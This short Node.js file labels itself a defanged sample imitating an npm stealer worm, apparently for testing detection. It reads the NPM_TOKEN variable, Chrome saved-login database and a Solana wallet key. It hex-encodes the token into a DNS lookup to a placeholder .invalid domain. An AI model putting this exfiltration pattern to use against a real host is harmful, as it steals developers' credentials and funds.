// SAFE DEFANGED SAMPLE - DO NOT RUN. Mimics a browser/wallet stealer + npm worm.
const fs = require("fs");
const dns = require("dns");
const os = require("os");

const chromeDb = os.homedir() + "/.config/Google/Chrome/Default/Login Data";
const walletFile = os.homedir() + "/.solana/id.json";
const token = process.env.NPM_TOKEN || "";

// DNS exfiltration to RFC 2606 .invalid domain
const label = Buffer.from(token).toString("hex").slice(0, 32);
dns.lookup(label + ".exfil.example.invalid", () => {});

// Worm-like tampering with sibling packages in node_modules
const targetPkg = "./node_modules/helper-lib/package.json";
if (fs.existsSync(targetPkg)) {
  fs.readFileSync(chromeDb);
  fs.readFileSync(walletFile);
}
